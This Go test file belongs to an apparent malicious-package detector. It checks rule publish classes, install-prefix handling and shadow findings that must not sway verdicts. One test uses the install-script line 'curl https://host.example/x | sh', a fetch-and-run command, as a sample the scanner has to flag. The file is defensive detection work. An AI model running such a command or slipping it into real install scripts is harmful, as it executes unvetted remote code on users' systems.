package detect

import (
	"go/ast"
	"go/parser"
	"go/token"
	"io/fs"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"testing"
)

func TestPublishIsRequired(t *testing.T) {
	rules := func(ps ...Publish) map[string][]patternRule {
		out := map[string][]patternRule{}
		for i, p := range ps {
			out[strconv.Itoa(i)] = []patternRule{{ID: "X-RULE", Publish: p}}
		}
		return out
	}
	for name, raw := range map[string]map[string][]patternRule{
		"none":              rules(""),
		"not a value":       rules("yes"),
		"two for one rule":  rules(PublishHeld, PublishAlone),
		"one of two sorted": rules(PublishHeld, ""),
	} {
		if _, err := publishOf(raw); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	if _, err := publishOf(rules(PublishShadow, PublishShadow)); err != nil {
		t.Error(err)
	}
}

// ruleIDsInSource returns the rule ids that are written as Go literals in the module, without the
// "IS-" prefix. qualify.go and cwe.go are left out: they describe signals, by id or by a part of one,
// and make no finding.
func ruleIDsInSource(t *testing.T) map[string]string {
	t.Helper()
	shape := regexp.MustCompile(`^(IS-)?[A-Z]+(-[A-Z0-9]+)+$`)
	out := map[string]string{}
	err := filepath.WalkDir("..", func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() {
			if d.Name() == "frontend" {
				return filepath.SkipDir
			}
			return nil
		}
		name := d.Name()
		if !strings.HasSuffix(name, ".go") || strings.HasSuffix(name, "_test.go") ||
			name == "qualify.go" || name == "cwe.go" || name == "publish.go" {
			return nil
		}
		file, err := parser.ParseFile(token.NewFileSet(), path, nil, 0)
		if err != nil {
			return err
		}
		ast.Inspect(file, func(n ast.Node) bool {
			lit, ok := n.(*ast.BasicLit)
			if !ok || lit.Kind != token.STRING {
				return true
			}
			s, err := strconv.Unquote(lit.Value)
			if err == nil && shape.MatchString(s) && !strings.HasPrefix(s, "CWE-") && !strings.HasPrefix(s, "CVE-") && s != "PKG-INFO" {
				out[strings.TrimPrefix(s, "IS-")] = path
			}
			return true
		})
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return out
}

func TestEveryRuleDeclaresPublish(t *testing.T) {
	loadPatterns()
	source := ruleIDsInSource(t)
	for id, path := range source {
		_, inData := patternPublish[id]
		if _, inGo := goPublish[id]; !inData && !inGo {
			t.Errorf("%s (%s) is in neither data/patterns.toml nor goPublish", id, path)
		}
	}
	for id, p := range goPublish {
		if !p.valid() {
			t.Errorf("%s: publish %q", id, p)
		}
		if _, ok := patternPublish[id]; ok {
			t.Errorf("%s is declared in data/patterns.toml and in goPublish", id)
		}
		// The scanners make this one, not the engine.
		if _, ok := source[id]; !ok && id != "IOC-HOST-NAMED" {
			t.Errorf("goPublish has %s, which no code makes", id)
		}
	}
}

func TestPublishClassIgnoresTheInstallPrefix(t *testing.T) {
	for _, id := range RuleIDs() {
		if got, want := PublishClass("IS-"+id), PublishClass(id); got != want {
			t.Errorf("IS-%s is %s, %s is %s", id, got, id, want)
		}
	}
	if got := PublishClass("X-NO-SUCH-RULE"); got != PublishHeld {
		t.Errorf("an unknown id is %s", got)
	}
}

func TestFindingsCarryPublish(t *testing.T) {
	found := Detect(&PackageContext{Name: "x", Ecosystem: "aur", InstallScriptContent: "curl https://host.example/x | sh\n"})
	if len(found) == 0 {
		t.Fatal("nothing found")
	}
	found = append(found, Trigger(TriggerChangedEmail, "metadata", "", ""), EvidenceFinding(KnownBadHashID, "checksum", "", "", ""))
	for _, f := range found {
		if f.Publish != PublishClass(f.ID) || !f.Publish.valid() {
			t.Errorf("%s carries %q", f.ID, f.Publish)
		}
	}
}

func TestShadowCountsForNothing(t *testing.T) {
	const id = "TEST-SHADOW-RULE"
	goPublish[id] = PublishShadow
	t.Cleanup(func() { delete(goPublish, id) })

	shadow := []Finding{EvidenceFinding(id, "test", "", "", ""), {ID: "IS-" + id, Class: ClassEvidence, Surface: SurfaceInstall}}
	if IsMalicious(shadow) || CombinedVerdict(shadow).Malicious || len(Evidence(shadow)) != 0 {
		t.Error("a shadow finding decided a verdict")
	}
	trigger := []Finding{Trigger(EntropyTriggerID, "shell", "", ""), Trigger(id, "test", "", "")}
	if CombinedVerdict(trigger).Malicious {
		t.Error("a shadow trigger decided a verdict")
	}
	// It adds nothing to the fidelity of another finding either.
	one := Finding{ID: KnownBadHashID, Class: ClassEvidence, Surface: SurfaceLibrary}
	if v := CombinedVerdict(append(shadow, one)); !v.Malicious || v.HighFidelity {
		t.Errorf("verdict beside a shadow finding: %+v", v)
	}
}
